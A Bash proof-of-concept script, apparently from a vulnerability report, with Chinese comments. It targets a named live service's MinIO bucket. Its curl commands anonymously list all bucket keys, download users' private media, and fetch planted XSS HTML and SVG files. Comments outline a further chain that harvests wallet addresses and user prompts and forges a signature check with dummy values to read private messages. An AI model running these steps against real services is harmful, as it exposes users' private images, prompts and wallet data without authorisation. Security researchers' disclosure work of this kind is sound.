#!/usr/bin/env bash
# ipfs.ai-smart.io MinIO 桶 smart 匿名 ListBucket + GetObject —— 最小复现
# 前置：目标可达；全程只读；务必 --noproxy '*' 直连源站（本机代理会造成假阴性）
set -u
TARGET="${TARGET:-https://ipfs.ai-smart.io}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
OUT="${OUT:-./ipfs_smart_$$}"; mkdir -p "$OUT"

# ---------- 0) 指纹：S3/MinIO 系（x-amz-* + etag），Cloudflare 前置 ----------
echo "[0] 指纹"
curl -sS --noproxy '*' -A "$UA" -D "$OUT/list.hdr" -o /dev/null \
  "$TARGET/smart?list-type=2&max-keys=1"
grep -iE '^(HTTP/|server:|x-amz-id-2:|x-amz-request-id:|x-ratelimit-limit:)' "$OUT/list.hdr"

# ---------- 1) ListBucket：匿名列举，全量 key ----------
echo "[1] ListBucket"
curl -sS --noproxy '*' -A "$UA" -D "$OUT/list_hdr.txt" \
  "$TARGET/smart?list-type=2&max-keys=1000" -o "$OUT/list.xml"
grep -o '<Name>[^<]*' "$OUT/list.xml" | head -1
echo -n "Key 数: "; grep -o '<Key>' "$OUT/list.xml" | wc -l
grep -o '<IsTruncated>[^<]*' "$OUT/list.xml" | head -1
# 用户媒体形态：32hex + 图片扩展名
echo -n "32hex 媒体 key 数: "; grep -oE '<Key>[0-9a-f]{32}\.(png|jpg|jpeg|webp|gif)' "$OUT/list.xml" | wc -l

# ---------- 2) GetObject：任取一个 key，两个别名对拍 ----------
KEY=$(grep -oE '<Key>[0-9a-f]{32}\.png' "$OUT/list.xml" | head -1 | sed 's/<Key>//')
echo "[2] GetObject key=$KEY"
curl -sS --noproxy '*' -A "$UA" -D "$OUT/media.hdr" -o "$OUT/a.bin" "$TARGET/media/$KEY"
curl -sS --noproxy '*' -A "$UA" -D "$OUT/smart.hdr" -o "$OUT/b.bin" "$TARGET/smart/$KEY"
grep -iE '^(HTTP/|content-type:|content-length:|etag:|last-modified:)' "$OUT/media.hdr"
sha256sum "$OUT/a.bin" "$OUT/b.bin"
# 两个 sha256 相同 => /media/ 与 /smart/ 指向同一桶根

# ---------- 3) 负向对照：不存在的 key 应返回 404 NoSuchKey（不是 NoSuchBucket） ----------
echo "[3] 负向对照"
curl -sS --noproxy '*' -A "$UA" -o "$OUT/404.xml" -w 'code=%{http_code}\n' \
  "$TARGET/media/doesnotexist-$(date +%s).png"
grep -o '<Code>[^<]*' "$OUT/404.xml"

# ---------- 4) 危险扩展直出（内容托管面） ----------
echo "[4] HTML/SVG 内联直出"
for f in i15029-xss.html i15029-p_lol.svg; do
  curl -sS --noproxy '*' -A "$UA" -D "$OUT/$f.hdr" -o "$OUT/$f" "$TARGET/smart/$f" || true
  echo "--- $f"; grep -iE '^(HTTP/|content-type:|content-disposition:|content-security-policy:)' "$OUT/$f.hdr"
done

# ---------- 与业务链交叉（可选） ----------
# 同库条目: forge /collection/mar/messages/history 签名仅非空校验
# 1) GET  /collection/mar/invite/list                          -> 批量真实钱包地址
# 2) GET  /collection/mar/conversations/history/<address>      -> conversationId（标题即用户 prompt）
# 3) POST /collection/mar/messages/history  {v/r/s/nonce/expire 全 "1"} -> 消息 contents 里的 /media/<key>
# 4) 桶内 key 与消息 URL 文件名一致；对象 Last-Modified 与消息 createdAt 相差 8h(UTC+8) => 同一批用户媒体
echo "done -> $OUT"
